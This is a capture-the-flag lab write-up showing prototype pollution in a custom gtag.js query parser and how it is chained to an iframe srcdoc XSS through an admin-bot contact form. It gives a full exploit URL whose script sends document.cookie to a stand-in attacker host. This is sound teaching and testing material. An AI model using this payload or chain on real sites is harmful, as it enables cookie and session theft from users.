# Prototype Pollution via gtag.js

**Category:** Web  
**Port:** 80

## Objective

Retrieve the `flag` cookie from the admin bot.

## Vulnerability

### Source — `gtag.js`, custom query string parser

```javascript
function setNested(obj, path, value) {
  var keys = path.replace(/[([^]]*)]/g, ".$1").split(".");
  var cur = obj;
  for (var i = 0; i < keys.length - 1; i++) {
    var k = keys[i];
    if (cur[k] === undefined) cur[k] = {};
    cur = cur[k];          // if k === "__proto__", cur = Object.prototype
  }
  cur[keys[keys.length - 1]] = value;   // writes to Object.prototype ← VULN
}
```

Passing `?__proto__[srcdoc]=<payload>` pollutes `Object.prototype.srcdoc`.

### Gadget — `vtp_enableRecaptcha`

```javascript
if (!_config.vtp_enableRecaptcha) return;   // guard
var doc = _config.srcdoc;                   // inherited from Object.prototype
var frame = document.createElement("iframe");
frame.setAttribute("srcdoc", doc);          // ← XSS sink
document.body.appendChild(frame);
```

Both parameters are required to trigger the sink:
- `__proto__[vtp_enableRecaptcha]=1` → enables iframe creation
- `__proto__[srcdoc]=<payload>`      → iframe content

### Vector — Contact form

The "URL to review" field is submitted to `POST /api/contact`.  
The admin bot visits the URL with its `flag` cookie.

You just need to send it a site URL with the payload in the query parameters.

## Exploit

### URL payload

```
http://127.0.0.1/?__proto__[vtp_enableRecaptcha]=1&__proto__[srcdoc]=<script>fetch('https://attacker.com/steal?c='+document.cookie)</script>
```

### Via the form (manually)

1. Open `http://localhost/#contact`  
2. Fill in name + message  
3. In the "URL to review" field, paste the payload URL above  
4. Click "Send message"  
5. The bot visits the URL → gtag.js parses params → prototype polluted → iframe injected → XSS → cookie exfiltrated  

## Full Flow

```
Attacker                         Server                      Admin bot
    |                                |                              |
    |-- POST /api/contact ---------->|                              |
    |   url = /?__proto__[srcdoc]=...|                              |
    |                                |-- POST bot /visit ---------->|
    |                                |   url = /?__proto__[...]     |
    |                                |              loads the page  |
    |                                |              gtag.js parses  |
    |                                |              Object.proto.   |
    |                                |              srcdoc polluted |
    |                                |              iframe injected |
    |                                |              XSS executed    |
    |<-- GET /steal?c=flag=... -------|<-- fetch(attacker) ---------|
```

## Build & Run

```bash
docker build -t prototype-pollution .
docker run -p 80:80 prototype-pollution
```